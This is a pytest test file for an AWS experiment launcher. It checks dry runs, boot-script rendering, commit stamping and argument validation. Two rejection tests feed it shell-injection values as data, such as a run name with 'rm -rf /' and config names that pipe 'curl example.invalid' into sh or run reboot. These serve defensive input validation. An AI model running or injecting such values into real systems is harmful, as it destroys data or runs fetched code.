# tests/test_infra.py
"""The cloud launcher: nothing here talks to AWS."""
import ast
import importlib.util
import os
import re
import pytest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def _launcher():
    spec = importlib.util.spec_from_file_location("launch_study", os.path.join(ROOT, "infra", "launch_study.py"))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _local_imports(module):
    with open(os.path.join(ROOT, module + ".py"), encoding="utf-8") as f:
        tree = ast.parse(f.read())
    names = set()
    for node in ast.walk(tree):                      # function-level imports included
        if isinstance(node, ast.Import):
            names |= {a.name.split(".")[0] for a in node.names}
        elif isinstance(node, ast.ImportFrom) and node.module and node.level == 0:
            names.add(node.module.split(".")[0])
    return {m for m in names if os.path.exists(os.path.join(ROOT, m + ".py"))}


def test_modules_cover_import_closure():
    seen, todo = set(), ["experiment_c"]
    while todo:
        m = todo.pop()
        if m not in seen:
            seen.add(m)
            todo += list(_local_imports(m))
    modules = set(_launcher().MODULES)
    assert {m + ".py" for m in seen} <= modules
    assert all(os.path.exists(os.path.join(ROOT, m)) for m in modules)


def test_dry_run_launches_nothing(monkeypatch, capsys):
    ls = _launcher()

    def forbidden(*a, **k):
        raise AssertionError("a dry run must not call aws")

    monkeypatch.setattr(ls.subprocess, "run", forbidden)
    assert ls.main(["--stage", "1", "--configs", "stage1_configs_a.json", "--run", "stage1a", "--dry-run"]) == 0
    out = capsys.readouterr().out
    assert "DRY RUN" in out and "coupled-learning-experiment-c-stage1" in out and "out/stage1a/" in out


def test_userdata_has_watchdog_and_terminate():
    ls = _launcher()
    text = ls.render_userdata(1, "stage1a", "--configs stage1_configs_a.json", 3600)
    assert text.count("shutdown -h now") == 2                 # the watchdog and the exit trap
    assert "sleep 3600; shutdown -h now" in text
    assert "--stage 1 --configs stage1_configs_a.json --nproc $(nproc --all) --out rows.jsonl" in text
    assert "out/stage1a" in text and "code/stage1a/" in text and "@@" not in text
    assert "OMP_NUM_THREADS=1" in text and "trap cleanup EXIT" in text
    assert "\r" not in text and text.startswith("#!/bin/bash\n")


def test_launcher_rejects_bad_arguments():
    ls = _launcher()
    with pytest.raises(SystemExit):
        ls.main(["--stage", "1", "--dry-run"])                           # stage 1 needs its configs
    with pytest.raises(SystemExit):
        ls.main(["--stage", "2", "--run", "a b; rm -rf /", "--dry-run"])  # the run name goes into a shell script


def test_launcher_rejects_a_configs_name_that_is_not_a_plain_file_name():
    # the configs file's base name is written into the boot script, which runs as root on the instance
    ls = _launcher()
    for bad in ("cfg; curl example.invalid | sh.json", "my configs.json", "$(reboot).json", "`reboot`.json",
                "-rf.json", "a&b.json"):
        with pytest.raises(SystemExit):
            ls.main(["--stage", "1", "--configs", bad, "--run", "ok", "--dry-run"])
    assert ls.main(["--stage", "1", "--configs", "some dir/stage1_configs-b.v2.json", "--run", "ok", "--dry-run"]) == 0


COMMIT = "0123456789abcdef0123456789abcdef01234567"


def test_launch_stamps_the_code_version_and_refuses_uncommitted_code(monkeypatch):
    # every row names the commit that produced it; a launch from uncommitted code would make that name
    # meaningless, so it is refused unless asked for. Nothing here reaches AWS: subprocess.run is replaced.
    ls = _launcher()
    calls = []

    class Done:
        returncode = 0; stdout = "i-0123456789abcdef0\n"; stderr = ""

    def fake_run(cmd, **kw):
        entry = {"cmd": list(cmd)}
        if cmd[:3] == ["aws", "s3", "cp"] and cmd[4].endswith("/CODE_VERSION"):
            with open(cmd[3], encoding="utf-8") as f:
                entry["text"] = f.read()
        calls.append(entry)
        return Done()

    monkeypatch.setattr(ls.subprocess, "run", fake_run)
    monkeypatch.setattr(ls, "code_version", lambda: COMMIT + "+dirty")
    with pytest.raises(SystemExit, match="not a clean commit"):
        ls.main(["--stage", "2", "--run", "t"])
    assert calls == []                                    # refused before anything was uploaded or launched
    monkeypatch.setattr(ls, "code_version", lambda: "unknown")
    with pytest.raises(SystemExit, match="not a clean commit"):
        ls.main(["--stage", "2", "--run", "t"])
    monkeypatch.setattr(ls, "code_version", lambda: COMMIT)
    assert ls.main(["--stage", "2", "--run", "t"]) == 0
    stamps = [c for c in calls if "text" in c]
    assert len(stamps) == 1 and stamps[0]["text"].strip() == COMMIT
    assert stamps[0]["cmd"][4] == f"s3://{ls.BUCKET}/{ls.PREFIX}/code/t/CODE_VERSION"
    assert sum(c["cmd"][:3] == ["aws", "ec2", "run-instances"] for c in calls) == 1
    calls.clear()
    monkeypatch.setattr(ls, "code_version", lambda: COMMIT + "+dirty")
    assert ls.main(["--stage", "2", "--run", "t", "--allow-dirty"]) == 0
    assert [c["text"].strip() for c in calls if "text" in c] == [COMMIT + "+dirty"]


def test_launcher_and_driver_agree_on_the_code_version():
    import experiment_c as ec
    ls = _launcher()
    assert ls.code_version() == ec.code_version()
    assert re.fullmatch(r"[0-9a-f]{40}(\+dirty)?", ls.code_version())
